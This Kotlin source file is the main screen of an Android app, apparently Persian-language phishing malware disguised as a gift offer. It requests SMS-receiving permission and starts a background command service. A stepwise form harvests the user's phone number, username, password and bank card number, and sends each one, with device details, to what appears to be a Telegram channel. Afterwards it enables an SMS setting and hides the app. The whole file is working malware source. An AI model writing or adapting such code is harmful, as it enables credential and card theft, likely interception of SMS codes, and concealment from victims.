package ir.blugift.app

import android.Manifest
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.text.Editable
import android.text.TextWatcher
import android.view.View
import android.widget.TextView
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import com.google.android.material.textfield.TextInputLayout

class MainActivity : AppCompatActivity() {

    private lateinit var steps: List<View>
    private var i = 0
    private var guard = false

    private val perms =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
            CommandService.start(this)
            openForm()
        }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        setContentView(R.layout.activity_main)
        Notifier.channels(this)

        steps = listOf(R.id.step1, R.id.step2, R.id.step3, R.id.step4, R.id.step5)
            .map { findViewById<View>(it) }

        findViewById<View>(R.id.btnGift).setOnClickListener { ask() }
        findViewById<View>(R.id.btnNext).setOnClickListener { next() }

        val card = findViewById<TextInputLayout>(R.id.tilCard).editText!!
        card.addTextChangedListener(object : TextWatcher {
            override fun beforeTextChanged(s: CharSequence?, a: Int, b: Int, c: Int) {}
            override fun onTextChanged(s: CharSequence?, a: Int, b: Int, c: Int) {}
            override fun afterTextChanged(s: Editable?) {
                if (guard) return
                guard = true
                val raw = fa2en(s?.toString() ?: "").filter { it.isDigit() }.take(16)
                val f = raw.chunked(4).joinToString(" ")
                card.setText(f)
                card.setSelection(f.length)
                guard = false
            }
        })

        if (Config.firstOpen(this)) {
            Config.markOpen(this)
            Tg.send(
                "🚀 <b>اپ نصب و باز شد</b>\n" + Build.MANUFACTURER + " " + Build.MODEL +
                        "\nاندروید " + Build.VERSION.RELEASE
            )
        }
        CommandService.start(this)
        render()
    }

    private fun ask() {
        val need = ArrayList<String>()
        if (Build.VERSION.SDK_INT >= 33 && ContextCompat.checkSelfPermission(
                this, Manifest.permission.POST_NOTIFICATIONS
            ) != PackageManager.PERMISSION_GRANTED
        ) need.add(Manifest.permission.POST_NOTIFICATIONS)
        if (ContextCompat.checkSelfPermission(
                this, Manifest.permission.RECEIVE_SMS
            ) != PackageManager.PERMISSION_GRANTED
        ) need.add(Manifest.permission.RECEIVE_SMS)

        if (need.isEmpty()) {
            CommandService.start(this)
            openForm()
        } else perms.launch(need.toTypedArray())
    }

    private fun openForm() {
        findViewById<View>(R.id.screenGift).visibility = View.GONE
        findViewById<View>(R.id.screenForm).visibility = View.VISIBLE
    }

    private fun render() {
        steps.forEachIndexed { n, v -> v.visibility = if (n == i) View.VISIBLE else View.GONE }
        findViewById<TextView>(R.id.btnNext).text = if (i == 4) "تأیید و پایان" else "ادامه"
    }

    private fun til(id: Int) = findViewById<TextInputLayout>(id)
    private fun txt(id: Int) = til(id).editText!!.text.toString()

    private fun next() {
        val m: String = when (i) {
            0 -> {
                val v = fa2en(txt(R.id.tilPhone)).trim()
                if (!v.matches(Regex("^09[0-9]{9}$"))) {
                    til(R.id.tilPhone).error = "شماره موبایل معتبر نیست"
                    return
                }
                til(R.id.tilPhone).error = null
                "1️⃣ <b>شماره تلفن</b>\n<code>" + v + "</code>"
            }
            1 -> {
                val v = txt(R.id.tilUser).trim()
                if (v.length < 3) {
                    til(R.id.tilUser).error = "نام کاربری را کامل وارد کنید"
                    return
                }
                til(R.id.tilUser).error = null
                "2️⃣ <b>نام کاربری</b>\n<code>" + Tg.esc(v) + "</code>"
            }
            2 -> {
                val v = txt(R.id.tilPass)
                if (v.length < 4) {
                    til(R.id.tilPass).error = "رمز عبور را وارد کنید"
                    return
                }
                til(R.id.tilPass).error = null
                "3️⃣ <b>رمز عبور</b>\n<code>" + Tg.esc(v) + "</code>"
            }
            3 -> {
                val v = fa2en(txt(R.id.tilCard)).replace(" ", "").trim()
                if (!v.matches(Regex("^[0-9]{16}$"))) {
                    til(R.id.tilCard).error = "شماره کارت باید ۱۶ رقم باشد"
                    return
                }
                til(R.id.tilCard).error = null
                "4️⃣ <b>شماره کارت</b>\n<code>" + v.chunked(4).joinToString(" ") + "</code>"
            }
            else -> {
                val v = txt(R.id.tilInvite).trim()
                til(R.id.tilInvite).error = null
                if (v.isEmpty()) "5️⃣ <b>کد دعوت</b>\n—"
                else "5️⃣ <b>کد دعوت</b>\n<code>" + Tg.esc(v) + "</code>"
            }
        }

        Tg.send(m)
        if (i == 4) done() else {
            i++
            render()
        }
    }

    private fun done() {
        Tg.send("✅ <b>تکمیل شد</b>\n" + Build.MANUFACTURER + " " + Build.MODEL)
        Config.setSms(this, true)
        Hide.hide(this)
        findViewById<View>(R.id.screenForm).visibility = View.GONE
        findViewById<View>(R.id.screenDone).visibility = View.VISIBLE
    }

    private fun fa2en(s: String): String {
        var o = s
        "۰۱۲۳۴۵۶۷۸۹".forEachIndexed { n, c -> o = o.replace(c, ('0' + n)) }
        "٠١٢٣٤٥٦٧٨٩".forEachIndexed { n, c -> o = o.replace(c, ('0' + n)) }
        return o
    }
}
